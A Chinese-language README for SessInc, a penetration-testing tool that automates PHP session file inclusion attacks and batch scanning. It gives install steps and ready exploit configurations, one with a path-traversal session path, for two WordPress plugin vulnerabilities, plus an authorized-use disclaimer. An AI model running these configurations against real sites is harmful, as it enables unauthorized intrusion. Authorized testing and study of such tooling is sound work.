# SessInc

一个帮助渗透测试人员快速进行 PHP Session 文件包含攻击的工具

支持 python3.12+ 环境

# 安装

通过 pip 安装

```sh
pip install sessinc
```

通过 uv 安装

```sh
uv tool install sessinc
uvx sessinc --version
```

从源码安装

```sh
git clone https://github.com/Caterpie771881/sessinc
cd sessinc
uv tool install .
uvx sessinc --version
```

# 主要功能

## 快速发起攻击

多个可调参数, 快速发起 session 文件包含攻击, 避免编写 exp 的重复劳动

## 批量验证漏洞

支持导入目标列表文件, 批量攻击并生成报告

通过调整参数可以高效率地完成大量目标的扫描

# 使用示例

## CVE-2025-1661

```toml
# cve_2025_1661.toml
[vuln]
arg = "template"
field = "params"

[request.params]
value = "a"
min_symbols = "1"
action = "woof_text_search"
```

```sh
sessinc -u https://target/wp-admin/admin-ajax.php --config cve_2025_1661.toml
```

## CVE-2025-2994

```toml
# cve_2025_2994.toml
[vuln]
arg = "__kubio-site-edit-iframe-classic-template"
field = "params"

[request.params]
__kubio-site-edit-iframe-preview = "true"

[request.headers]
Referer = "https://target/"

[session]
save_path = "../../../../../../../../tmp/"
```

```sh
sessinc -u https://target --config cve_2025_2994.toml
```

# 免责声明

本工具仅限于在 CTF 竞赛或获得合法授权的渗透测试场景中使用。若需验证本工具的功能，请自行搭建测试环境。

在利用本工具开展检测活动时，您必须确保该行为严格遵守当地法律法规，并且已获得充分授权。严禁对未经授权的目标实施扫描。

如您在使用本工具期间出现任何违法行为，您将独自承担由此引发的全部后果，我们概不承担任何法律责任及连带责任。

在安装并使用本工具前，请您务必审慎阅读、充分理解各条款内容。

除非您已充分阅读、完全理解并接受本协议所有条款，否则，请您不要安装并使用本工具。您的使用行为，或您通过其他任何形式明确或暗示地表示接受本协议，均表明您已阅读并同意受本协议条款的约束。
